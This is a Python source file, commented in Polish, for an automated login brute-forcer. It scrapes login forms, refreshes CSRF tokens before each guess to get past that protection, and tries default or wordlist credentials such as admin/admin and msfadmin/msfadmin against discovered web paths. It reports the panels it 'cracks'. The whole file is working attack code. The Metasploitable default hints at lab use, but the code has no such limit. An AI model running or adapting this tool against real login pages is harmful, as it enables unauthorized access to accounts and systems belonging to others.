from urllib.parse import urljoin
import requests
from bs4 import BeautifulSoup
import warnings
import os

warnings.filterwarnings('ignore', message='Unverified HTTPS request')

def extract_form_details(url, session):
    """Pobiera formularz i wyciąga jednorazowe tokeny CSRF."""
    try:
        response = session.get(url, timeout=5, verify=False, allow_redirects=True)
        soup = BeautifulSoup(response.text, 'html.parser')
        
        forms = soup.find_all('form')
        if not forms:
            return None, "Brak tagu <form> na stronie."

        for form in forms:
            inputs = []
            has_password = False
            
            for input_tag in form.find_all('input'):
                input_name = input_tag.get('name')
                input_type = input_tag.get('type', 'text')
                input_value = input_tag.get('value', '') 
                
                if input_type == 'password':
                    has_password = True
                    
                if input_name:
                    inputs.append({"name": input_name, "type": input_type, "value": input_value})
            
            if not has_password:
                continue
                
            action = form.get('action')
            if not action:
                action = response.url 
            else:
                # Automatycznie, inteligentnie scala adresy
                action = urljoin(response.url, action)

            return {"action": action, "inputs": inputs}, "OK"
            
        return None, "Brak pola password."
    except Exception as e:
        return None, str(e)

def run_auth_bruteforce(fuzz_results, pass_wordlist=None, verbose=False):
    if not fuzz_results or not fuzz_results.get("discovered_paths"):
        return None

    credentials = []
    if pass_wordlist and os.path.exists(pass_wordlist):
        with open(pass_wordlist, 'r', encoding='utf-8', errors='ignore') as f:
            for line in f:
                parts = line.strip().split(':')
                if len(parts) == 2:
                    credentials.append((parts[0], parts[1]))
    else:
        credentials = [
            ("admin", "admin"), ("root", "root"), ("root", ""), 
            ("msfadmin", "msfadmin"), ("user", "user")
        ]

    bruteforce_results = {"ip": fuzz_results.get("ip"), "successful_logins": []}

    if verbose:
        print(f"\n[AUTH BRUTEFORCE - HEURISTIC ANALYSIS]")
        print("-" * 60)

    for path_data in fuzz_results.get("discovered_paths"):
        url = path_data['url']
        session = requests.Session()
        
        # 1. Pierwsze wejście, żeby poznać nazwy pół (user_field, pass_field)
        initial_form, reason = extract_form_details(url, session)
        if not initial_form:
            if verbose: print(f"[-] Odrzucono {url} -> {reason}")
            continue
            
        action_url = initial_form['action']
        user_field, pass_field = None, None
        
        for inp in initial_form['inputs']:
            if inp['type'] == 'password':
                pass_field = inp['name']
            elif inp['type'] in ['text', 'email'] and not user_field:
                user_field = inp['name']
                
        if not user_field or not pass_field:
            continue 
            
        if verbose:
            print(f"[*] ROZPOCZYNAM ATAK NA: {url}")
            print(f"    -> Pola: '{user_field}' & '{pass_field}' (Bypass CSRF aktywny)")

        # 2. PĘTLA ATAKU (Z odświeżaniem tokenów CSRF)
        for username, password in credentials:
            # Wchodzimy na stronę przed KAŻDYM strzałem, żeby pobrać świeży token!
            fresh_form, _ = extract_form_details(url, session)
            if not fresh_form:
                continue # Jeśli strona padła, pomijamy
                
            # Zbieramy świeże ukryte pola
            payload = {}
            for inp in fresh_form['inputs']:
                if inp['type'] not in ['text', 'password', 'email']:
                    payload[inp['name']] = inp.get('value', '')
                    
            # Wkładamy nasze hasło do świeżego formularza
            payload[user_field] = username
            payload[pass_field] = password
            
            try:
                # Strzał do serwera
                resp = session.post(action_url, data=payload, timeout=5, verify=False, allow_redirects=True)
                
          
                
                is_success = False
                text_lower = resp.text.lower()
                
                # HEURYSTYKA 4.0: Analiza DOM (Document Object Model)
                # Zamiast szukać słowa w tekście, parsujemy odpowiedź i szukamy konkretnego TAGU <input>
                soup_resp = BeautifulSoup(resp.text, 'html.parser')
                
                # Szukamy pola input, którego atrybut 'name' zgadza się z naszym pass_field
                password_input = soup_resp.find('input', {'name': pass_field})
                
                # Jeśli tego konkretnego pola <input> już nie ma w strukturze strony, jesteśmy w panelu!
                if not password_input:
                    # Bezpieczniki błędów twardych
                    if "access denied" not in text_lower and "1045" not in text_lower and "token mismatch" not in text_lower:
                        is_success = True

                if is_success:
                    if verbose: print(f"[+++] ZŁAMANO PANEL! URL: {url} | Poświadczenia: {username} : {password}")
                    bruteforce_results["successful_logins"].append({
                        "url": url, "username": username, "password": password
                    })
                    break # Hasło znalezione, nie strzelamy dalej!
                    
            except Exception as e:
                if verbose: print(f"[!] Błąd ataku na {url}: {e}")

    if verbose: print("-" * 60)
    return bruteforce_results
